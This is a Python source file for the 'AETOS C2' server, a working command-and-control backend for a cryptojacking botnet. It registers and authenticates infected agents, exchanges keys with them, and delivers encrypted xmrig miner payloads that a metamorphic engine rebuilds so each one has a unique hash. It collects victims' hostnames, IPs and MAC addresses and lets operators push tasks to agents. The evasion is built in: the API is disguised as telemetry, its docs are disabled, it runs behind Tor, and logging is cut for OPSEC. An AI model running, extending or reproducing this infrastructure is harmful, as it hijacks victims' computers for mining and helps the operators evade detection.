"""
AETOS C2 — FastAPI Server
──────────────────────────
Main C2 server application. Exposes two API surfaces:

  1. Agent API  — Endpoints for agent registration, authentication,
                  key exchange, payload delivery, and task retrieval.
                  Designed to look like a generic telemetry/analytics API.

  2. Operator API — Dashboard, agent management, task creation,
                    and system monitoring. Protected by JWT auth.

The server is designed to run behind a Tor Hidden Service.
"""

import os
import hashlib
import logging
import asyncio
from datetime import datetime, timezone
from typing import Optional
from pathlib import Path
from contextlib import asynccontextmanager

from fastapi import FastAPI, Request, Response, HTTPException, Depends, WebSocket
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from pydantic import BaseModel

import config
from models import (
    Agent, Task, PayloadDelivery, Operator, CampaignConfig,
    AgentStatus, TaskStatus, TaskType,
    get_engine, get_session_factory, init_database,
)
from auth import (
    AgentAuthenticator, SessionManager, OperatorAuthenticator,
    generate_server_ecdh_keypair, compute_shared_secret, derive_session_keys,
    aes_gcm_encrypt,
)
from tasking import TaskManager, build_mining_params
from metamorphic import MetamorphicEngine


# ─── Logging ────────────────────────────────────────────────────────────────────

logging.basicConfig(
    level=getattr(logging, config.LOG_LEVEL),
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler(config.LOG_FILE),
    ]
)
logger = logging.getLogger("aetos.c2")


# ─── Global State ──────────────────────────────────────────────────────────────

agent_auth = AgentAuthenticator()
session_mgr = SessionManager()
task_mgr = TaskManager()
op_auth = OperatorAuthenticator()
metamorphic = MetamorphicEngine()
security = HTTPBearer(auto_error=False)

# In-memory ECDH server keypairs per agent (temporary, destroyed after key exchange)
_server_keypairs: dict = {}

# WebSocket connections for live dashboard updates
_ws_connections: list = []


# ─── Pydantic Models ──────────────────────────────────────────────────────────

class AgentRegisterRequest(BaseModel):
    agent_id: str
    campaign: str = "default"
    os: str = "linux"
    arch: str = "x86_64"
    response: Optional[str] = None  # HMAC response for auth step 2

class HandshakeRequest(BaseModel):
    agent_id: str
    public_key: str  # Agent's ECDH public key (hex)

class PayloadRequest(BaseModel):
    agent_id: str
    action: str = "request_payload"
    mac: Optional[str] = None

class CheckinRequest(BaseModel):
    agent_id: str
    status: Optional[str] = None
    hashrate: Optional[float] = None
    task_results: Optional[list] = None

class OperatorLoginRequest(BaseModel):
    username: str
    password: str

class CreateTaskRequest(BaseModel):
    agent_id: str
    task_type: str
    parameters: Optional[dict] = None

class BroadcastTaskRequest(BaseModel):
    task_type: str
    parameters: Optional[dict] = None
    campaign_id: Optional[str] = None


# ─── Application Lifecycle ─────────────────────────────────────────────────────

@asynccontextmanager
async def lifespan(app: FastAPI):
    """Application startup/shutdown lifecycle."""
    # Startup
    logger.info("AETOS C2 Server starting...")

    # Initialize database
    engine = get_engine(use_sqlite=True)  # SQLite for dev; set False for PostgreSQL
    app.state.engine = engine
    app.state.session_factory = get_session_factory(engine)
    await init_database(engine)

    # Create default operator account if none exist
    async with app.state.session_factory() as db:
        from sqlalchemy import select, func
        result = await db.execute(select(func.count(Operator.id)))
        count = result.scalar()
        if count == 0:
            default_op = Operator(
                username=config.OPERATOR_USERNAME,
                password_hash=op_auth.hash_password(config.OPERATOR_PASSWORD),
                role="admin",
            )
            db.add(default_op)
            await db.commit()
            logger.info(f"Default operator created: {config.OPERATOR_USERNAME}")

    # Verify metamorphic engine
    engine_status = metamorphic.verify_setup()
    logger.info(f"Metamorphic engine status: {engine_status}")

    # Start background task for agent timeout cleanup
    cleanup_task = asyncio.create_task(_periodic_cleanup(app))

    logger.info(f"C2 Server ready on {config.LISTEN_HOST}:{config.LISTEN_PORT}")

    yield

    # Shutdown
    cleanup_task.cancel()
    await app.state.engine.dispose()
    logger.info("AETOS C2 Server shutdown complete")


# ─── FastAPI Application ────────────────────────────────────────────────────────

app = FastAPI(
    title="Telemetry Service",  # Benign-looking title
    docs_url=None,              # Disable Swagger UI
    redoc_url=None,             # Disable ReDoc
    openapi_url=None,           # Disable OpenAPI schema
    lifespan=lifespan,
)

# Serve frontend static files
frontend_path = config.FRONTEND_DIR
if frontend_path.exists():
    app.mount("/static", StaticFiles(directory=str(frontend_path)), name="static")


# ─── Dependency Injection ──────────────────────────────────────────────────────

async def get_db():
    """Get an async database session."""
    async with app.state.session_factory() as session:
        yield session

async def verify_operator(credentials: HTTPAuthorizationCredentials = Depends(security)):
    """Verify operator JWT token."""
    if not credentials:
        raise HTTPException(status_code=401, detail="Not authenticated")
    
    payload = op_auth.verify_token(credentials.credentials)
    if not payload:
        raise HTTPException(status_code=401, detail="Invalid or expired token")
    
    return payload


# ═══════════════════════════════════════════════════════════════════════════════
# AGENT API — Disguised as telemetry/analytics endpoints
# ═══════════════════════════════════════════════════════════════════════════════

@app.post(config.ENDPOINT_REGISTER)
async def agent_register(req: AgentRegisterRequest, db=Depends(get_db)):
    """
    Agent registration and HMAC challenge-response authentication.
    
    Step 1 (no response field): Generate and return challenge nonce.
    Step 2 (with response field): Verify HMAC response.
    """
    from sqlalchemy import select

    if req.response:
        # ── Step 2: Verify HMAC response ──
        result = await db.execute(select(Agent).where(Agent.id == req.agent_id))
        agent = result.scalar_one_or_none()

        if not agent or not agent.challenge_nonce:
            return JSONResponse({"status": "error", "message": "Unknown agent"}, status_code=400)

        if agent_auth.verify_response(agent.challenge_nonce, req.response):
            agent.status = AgentStatus.AUTHENTICATED
            agent.challenge_nonce = None  # Consume the nonce
            agent.update_last_seen()
            await db.commit()

            logger.info(f"Agent {req.agent_id[:12]}... authenticated")
            await _broadcast_ws({"event": "agent_auth", "agent_id": req.agent_id})

            return {"status": "authenticated"}
        else:
            logger.warning(f"Agent {req.agent_id[:12]}... failed authentication")
            return JSONResponse({"status": "error", "message": "Invalid response"}, status_code=403)

    else:
        # ── Step 1: Register and challenge ──
        result = await db.execute(select(Agent).where(Agent.id == req.agent_id))
        agent = result.scalar_one_or_none()

        if not agent:
            agent = Agent(
                id=req.agent_id,
                campaign_id=req.campaign,
                os_type=req.os,
                architecture=req.arch,
                status=AgentStatus.REGISTERED,
            )
            db.add(agent)
            logger.info(f"New agent registered: {req.agent_id[:12]}... [{req.campaign}]")

        # Generate challenge nonce
        challenge = agent_auth.generate_challenge()
        agent.challenge_nonce = challenge
        await db.commit()

        return {"challenge": challenge}


@app.post(config.ENDPOINT_HANDSHAKE)
async def agent_handshake(req: HandshakeRequest, db=Depends(get_db)):
    """
    ECDH key exchange with an authenticated agent.
    Establishes session encryption keys.
    """
    from sqlalchemy import select

    result = await db.execute(select(Agent).where(Agent.id == req.agent_id))
    agent = result.scalar_one_or_none()

    if not agent or agent.status not in (AgentStatus.AUTHENTICATED, AgentStatus.ACTIVE):
        return JSONResponse({"status": "error"}, status_code=403)

    try:
        # Generate server-side ECDH key pair
        server_pub, server_priv = generate_server_ecdh_keypair()

        # Compute shared secret
        agent_pub_bytes = bytes.fromhex(req.public_key)
        shared_secret = compute_shared_secret(server_priv, agent_pub_bytes)

        # Derive session keys
        enc_key, mac_key = derive_session_keys(shared_secret, req.agent_id)

        # Store session
        session_mgr.store_session(req.agent_id, enc_key, mac_key)

        # Update agent status
        agent.status = AgentStatus.ACTIVE
        agent.public_key_hex = req.public_key
        agent.session_key_hash = hashlib.sha256(enc_key).hexdigest()[:32]
        agent.update_last_seen()
        await db.commit()

        # Securely wipe server private key
        server_priv = b'\x00' * len(server_priv)

        logger.info(f"Key exchange complete with agent {req.agent_id[:12]}...")
        await _broadcast_ws({"event": "agent_active", "agent_id": req.agent_id})

        return {"public_key": server_pub.hex()}

    except Exception as e:
        logger.error(f"Key exchange failed for {req.agent_id[:12]}...: {e}")
        return JSONResponse({"status": "error"}, status_code=500)


@app.post(config.ENDPOINT_PAYLOAD)
async def agent_payload(req: PayloadRequest, db=Depends(get_db)):
    """
    Deliver an encrypted, metamorphically-generated payload to an agent.
    Each delivery produces a binary with a unique hash.
    """
    from sqlalchemy import select

    # Verify agent session exists
    session = session_mgr.get_session(req.agent_id)
    if not session:
        return JSONResponse({"status": "error"}, status_code=403)

    result = await db.execute(select(Agent).where(Agent.id == req.agent_id))
    agent = result.scalar_one_or_none()
    if not agent or agent.status != AgentStatus.ACTIVE:
        return JSONResponse({"status": "error"}, status_code=403)

    # Generate unique payload via metamorphic engine
    mining_config = dict(config.DEFAULT_MINING_CONFIG)
    mining_config["worker"] = mining_config["worker"].format(agent_id=req.agent_id[:8])

    binary_data, meta = metamorphic.generate_payload(
        module_name="xmrig_wrapper",
        agent_id=req.agent_id,
        extra_config=mining_config,
    )

    if binary_data is None:
        logger.error(f"Payload generation failed for {req.agent_id[:12]}...: {meta.get('error')}")
        return JSONResponse({"status": "error", "message": "Payload unavailable"}, status_code=503)

    # Encrypt payload with session key
    encrypted = aes_gcm_encrypt(binary_data, session['encryption_key'])

    # Record delivery
    delivery = PayloadDelivery(
        agent_id=req.agent_id,
        payload_hash=meta["binary_hash"],
        payload_size=len(binary_data),
        payload_type="xmrig_wrapper",
        transforms_applied=meta["transforms"],
        compilation_time_ms=meta["compile_time_ms"],
        encryption_key_hash=hashlib.sha256(session['encryption_key']).hexdigest()[:32],
    )
    db.add(delivery)

    agent.update_last_seen()
    await db.commit()

    logger.info(
        f"Payload delivered to {req.agent_id[:12]}... "
        f"[hash={meta['binary_hash'][:16]}... size={len(encrypted)}]"
    )
    await _broadcast_ws({
        "event": "payload_delivered",
        "agent_id": req.agent_id,
        "hash": meta["binary_hash"][:16],
        "size": len(encrypted),
    })

    # Return raw encrypted bytes
    return Response(content=encrypted, media_type="application/octet-stream")


@app.post(config.ENDPOINT_CHECKIN)
async def agent_checkin(req: CheckinRequest, db=Depends(get_db)):
    """
    Agent periodic check-in. Updates status and retrieves pending tasks.
    """
    from sqlalchemy import select

    session = session_mgr.get_session(req.agent_id)
    if not session:
        return JSONResponse({"status": "error"}, status_code=403)

    result = await db.execute(select(Agent).where(Agent.id == req.agent_id))
    agent = result.scalar_one_or_none()
    if not agent:
        return JSONResponse({"status": "error"}, status_code=404)

    # Update agent state
    agent.update_last_seen()
    if req.hashrate is not None:
        agent.current_hashrate = req.hashrate
        agent.status = AgentStatus.MINING
    if req.status:
        try:
            agent.status = AgentStatus(req.status)
        except ValueError:
            pass

    # Process task results if any
    if req.task_results:
        for tr in req.task_results:
            task_id = tr.get("task_id")
            status = tr.get("status", "completed")
            result_text = tr.get("result", "")
            error_text = tr.get("error", "")

            try:
                ts = TaskStatus(status)
            except ValueError:
                ts = TaskStatus.COMPLETED

            await task_mgr.update_task_status(db, task_id, ts, result_text, error_text)

    # Get pending tasks for this agent
    pending = await task_mgr.get_pending_tasks(db, req.agent_id)
    await db.commit()

    # Serialize tasks for agent
    tasks = []
    for t in pending:
        tasks.append({
            "task_id": t.id,
            "type": t.task_type.value if hasattr(t.task_type, 'value') else t.task_type,
            "parameters": t.parameters,
        })

    await _broadcast_ws({
        "event": "agent_checkin",
        "agent_id": req.agent_id,
        "hashrate": req.hashrate,
        "pending_tasks": len(tasks),
    })

    return {"status": "ok", "tasks": tasks}


# ═══════════════════════════════════════════════════════════════════════════════
# OPERATOR API — Dashboard and management endpoints
# ═══════════════════════════════════════════════════════════════════════════════

@app.post("/api/operator/login")
async def operator_login(req: OperatorLoginRequest, db=Depends(get_db)):
    """Authenticate operator and return JWT token."""
    from sqlalchemy import select

    result = await db.execute(
        select(Operator).where(Operator.username == req.username)
    )
    operator = result.scalar_one_or_none()

    if not operator or not op_auth.verify_password(req.password, operator.password_hash):
        logger.warning(f"Failed operator login attempt: {req.username}")
        raise HTTPException(status_code=401, detail="Invalid credentials")

    token = op_auth.create_token(operator.username, operator.role)
    operator.last_login = datetime.now(timezone.utc)
    await db.commit()

    logger.info(f"Operator '{req.username}' logged in")
    return {"token": token, "role": operator.role}


@app.get("/api/operator/agents")
async def list_agents(
    db=Depends(get_db),
    operator=Depends(verify_operator),
):
    """List all registered agents."""
    from sqlalchemy import select

    result = await db.execute(select(Agent).order_by(Agent.last_seen.desc()))
    agents = result.scalars().all()

    return [{
        "id": a.id,
        "campaign": a.campaign_id,
        "status": a.status.value if hasattr(a.status, 'value') else a.status,
        "os": a.os_type,
        "arch": a.architecture,
        "hostname": a.hostname,
        "external_ip": a.external_ip,
        "last_seen": a.last_seen.isoformat() if a.last_seen else None,
        "first_seen": a.first_seen.isoformat() if a.first_seen else None,
        "check_ins": a.check_in_count,
        "hashrate": a.current_hashrate,
        "total_hashes": a.total_hashes,
    } for a in agents]


@app.get("/api/operator/agents/{agent_id}")
async def get_agent_detail(
    agent_id: str,
    db=Depends(get_db),
    operator=Depends(verify_operator),
):
    """Get detailed information about a specific agent."""
    from sqlalchemy import select

    result = await db.execute(select(Agent).where(Agent.id == agent_id))
    agent = result.scalar_one_or_none()
    if not agent:
        raise HTTPException(status_code=404, detail="Agent not found")

    tasks = await task_mgr.get_agent_task_history(db, agent_id, limit=20)

    return {
        "agent": {
            "id": agent.id,
            "campaign": agent.campaign_id,
            "status": agent.status.value if hasattr(agent.status, 'value') else agent.status,
            "os": agent.os_type,
            "arch": agent.architecture,
            "hostname": agent.hostname,
            "cpu_model": agent.cpu_model,
            "cpu_cores": agent.cpu_cores,
            "ram_mb": agent.ram_mb,
            "internal_ip": agent.internal_ip,
            "external_ip": agent.external_ip,
            "mac_address": agent.mac_address,
            "last_seen": agent.last_seen.isoformat() if agent.last_seen else None,
            "first_seen": agent.first_seen.isoformat() if agent.first_seen else None,
            "check_ins": agent.check_in_count,
            "hashrate": agent.current_hashrate,
            "total_hashes": agent.total_hashes,
            "has_active_session": session_mgr.get_session(agent_id) is not None,
        },
        "tasks": [{
            "id": t.id,
            "type": t.task_type.value if hasattr(t.task_type, 'value') else t.task_type,
            "status": t.status.value if hasattr(t.status, 'value') else t.status,
            "created": t.created_at.isoformat() if t.created_at else None,
            "completed": t.completed_at.isoformat() if t.completed_at else None,
            "result": t.result,
            "error": t.error,
        } for t in tasks],
    }


@app.post("/api/operator/task")
async def create_task(
    req: CreateTaskRequest,
    db=Depends(get_db),
    operator=Depends(verify_operator),
):
    """Create a task for a specific agent."""
    try:
        task_type = TaskType(req.task_type)
    except ValueError:
        raise HTTPException(status_code=400, detail=f"Invalid task type: {req.task_type}")

    task = await task_mgr.create_task(
        db, req.agent_id, task_type, req.parameters or {},
        issued_by=operator.get("sub", "operator"),
    )

    logger.info(f"Task {task.id} ({req.task_type}) created for agent {req.agent_id[:12]}...")
    await _broadcast_ws({
        "event": "task_created",
        "task_id": task.id,
        "agent_id": req.agent_id,
        "type": req.task_type,
    })

    return {"task_id": task.id, "status": "pending"}


@app.post("/api/operator/broadcast")
async def broadcast_task(
    req: BroadcastTaskRequest,
    db=Depends(get_db),
    operator=Depends(verify_operator),
):
    """Broadcast a task to all active agents."""
    try:
        task_type = TaskType(req.task_type)
    except ValueError:
        raise HTTPException(status_code=400, detail=f"Invalid task type: {req.task_type}")

    tasks = await task_mgr.create_broadcast_task(
        db, task_type, req.parameters,
        campaign_id=req.campaign_id,
        issued_by=operator.get("sub", "operator"),
    )

    logger.info(f"Broadcast task ({req.task_type}) sent to {len(tasks)} agents")
    return {"count": len(tasks), "task_type": req.task_type}


@app.get("/api/operator/dashboard")
async def dashboard_stats(
    db=Depends(get_db),
    operator=Depends(verify_operator),
):
    """Get dashboard statistics."""
    from sqlalchemy import select, func

    # Agent stats
    agent_stats = {}
    for status in AgentStatus:
        result = await db.execute(
            select(func.count(Agent.id)).where(Agent.status == status)
        )
        agent_stats[status.value] = result.scalar()

    # Task stats
    task_stats = await task_mgr.get_task_summary(db)

    # Total hashrate
    result = await db.execute(
        select(func.sum(Agent.current_hashrate)).where(Agent.status == AgentStatus.MINING)
    )
    total_hashrate = result.scalar() or 0

    # Metamorphic engine stats
    engine_stats = metamorphic.stats

    # Active sessions
    active_sessions = session_mgr.active_count

    return {
        "agents": agent_stats,
        "tasks": task_stats,
        "total_hashrate": total_hashrate,
        "active_sessions": active_sessions,
        "metamorphic": engine_stats,
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }


@app.get("/api/operator/metamorphic/status")
async def metamorphic_status(operator=Depends(verify_operator)):
    """Get metamorphic engine status."""
    return metamorphic.verify_setup()


@app.get("/api/operator/metamorphic/modules")
async def list_modules(operator=Depends(verify_operator)):
    """List available payload modules."""
    return metamorphic.list_modules()


# ─── WebSocket for Live Dashboard ──────────────────────────────────────────────

@app.websocket("/ws/dashboard")
async def websocket_dashboard(websocket: WebSocket):
    """WebSocket endpoint for real-time dashboard updates."""
    # Verify auth via query param
    token = websocket.query_params.get("token")
    if not token or not op_auth.verify_token(token):
        await websocket.close(code=4001)
        return

    await websocket.accept()
    _ws_connections.append(websocket)
    
    try:
        while True:
            # Keep connection alive, receive client messages
            data = await websocket.receive_text()
    except Exception:
        pass
    finally:
        _ws_connections.remove(websocket)


async def _broadcast_ws(data: dict):
    """Broadcast an event to all connected dashboard WebSockets."""
    import json
    message = json.dumps(data)
    dead = []
    for ws in _ws_connections:
        try:
            await ws.send_text(message)
        except Exception:
            dead.append(ws)
    for ws in dead:
        _ws_connections.remove(ws)


# ─── Dashboard HTML ────────────────────────────────────────────────────────────

@app.get("/", response_class=HTMLResponse)
async def serve_dashboard():
    """Serve the operator dashboard."""
    index_path = config.FRONTEND_DIR / "index.html"
    if index_path.exists():
        return HTMLResponse(content=index_path.read_text())
    return HTMLResponse(content="<h1>AETOS C2</h1><p>Frontend not deployed.</p>")


# ─── Background Tasks ──────────────────────────────────────────────────────────

async def _periodic_cleanup(app: FastAPI):
    """Periodically clean up expired sessions and mark dead agents."""
    while True:
        try:
            await asyncio.sleep(300)  # Every 5 minutes

            # Clean expired sessions
            session_mgr.cleanup_expired(config.AGENT_TIMEOUT_SECONDS)

            # Mark dead agents
            async with app.state.session_factory() as db:
                from sqlalchemy import select
                cutoff = datetime.now(timezone.utc) - \
                         __import__('datetime').timedelta(seconds=config.AGENT_TIMEOUT_SECONDS)

                result = await db.execute(
                    select(Agent).where(
                        Agent.status.in_([AgentStatus.ACTIVE, AgentStatus.MINING]),
                        Agent.last_seen < cutoff,
                    )
                )
                stale_agents = result.scalars().all()
                for agent in stale_agents:
                    agent.status = AgentStatus.DEAD
                    logger.info(f"Agent {agent.id[:12]}... marked as DEAD (timeout)")

                # Expire old tasks
                expired_count = await task_mgr.expire_old_tasks(db)
                if expired_count > 0:
                    logger.info(f"Expired {expired_count} stale tasks")

                await db.commit()

        except asyncio.CancelledError:
            break
        except Exception as e:
            logger.error(f"Cleanup task error: {e}")


# ─── Main Entry ────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(
        "server:app",
        host=config.LISTEN_HOST,
        port=config.LISTEN_PORT,
        log_level=config.LOG_LEVEL.lower(),
        access_log=False,  # Minimize logging for OPSEC
    )
